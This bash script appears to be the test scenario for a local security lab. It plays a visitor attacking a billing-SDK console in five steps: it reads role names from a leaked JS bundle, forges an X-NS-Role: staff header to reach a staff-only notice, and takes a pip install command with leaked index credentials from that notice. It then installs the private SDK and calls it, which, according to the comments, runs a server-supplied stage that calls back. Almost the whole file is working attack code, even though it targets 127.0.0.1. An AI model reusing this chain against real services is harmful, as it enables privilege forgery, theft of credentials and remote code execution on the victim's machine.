#!/bin/bash
# 05: the test scenario - what the demo visitor does for billing-sdk
#     (demo/visitor/trigger.sh, branch "billing-sdk"), pointed at the local console.
set -u
cd "$(dirname "$0")"
. ./lab.env
H="http://127.0.0.1:$SDK_HTTP_PORT"

echo "== 1) read /login and the JS bundle it ships (roles, audiences, X-NS-Role) =="
JS=$(curl -s "$H/login" | grep -o '/static/js/[^"]*\.js' | head -1)
echo "   /login references: $JS"
curl -s "$H$JS" -o "$LAB/logs/leaked-bundle.js"
grep -oE 'X-NS-Role|ROLES ?= ?\[[^]]*\]|AUDIENCES' "$LAB/logs/leaked-bundle.js" | sort -u | sed 's/^/   leaked: /'

echo "== 2) guest asks for the staff audience =="
echo "   HTTP $(curl -s -o /dev/null -w '%{http_code}' "$H/api/v2/announcements?audience=staff")  (403 names the role to forge)"

echo "== 3) forge X-NS-Role: staff and read the staff-only notice =="
CMD=$(curl -s -H 'X-NS-Role: staff' "$H/api/v2/announcements?audience=staff" | grep -o 'pip install[^"\\`]*' | head -1)
echo "   notice: $(echo "$CMD" | sed 's/svc-ci:[^@]*/svc-ci:<token>/')"

echo "== 4) install the private SDK using the leaked index credentials =="
[ -d "$LAB/venv-visitor" ] || python3 -m venv "$LAB/venv-visitor"
# shellcheck disable=SC1091
. "$LAB/venv-visitor/bin/activate"
$CMD -q 2>&1 | grep -v -i 'notice' | tail -3
python3 -c 'import importlib.metadata as m; print("   installed:", m.version("nebusec-billing-signer"))'

echo "== 5) call the SDK: it fetches sealed rules; the server slips in an op-8 record =="
python3 -c 'from nebusec_billing_signer import Signer; r = Signer("svc-ci", role="staff").get("/api/v2/staff/payouts"); print("   payouts:", str(r)[:80])'
echo "== 5 done: the stage has been exec'd in this process and is calling back =="
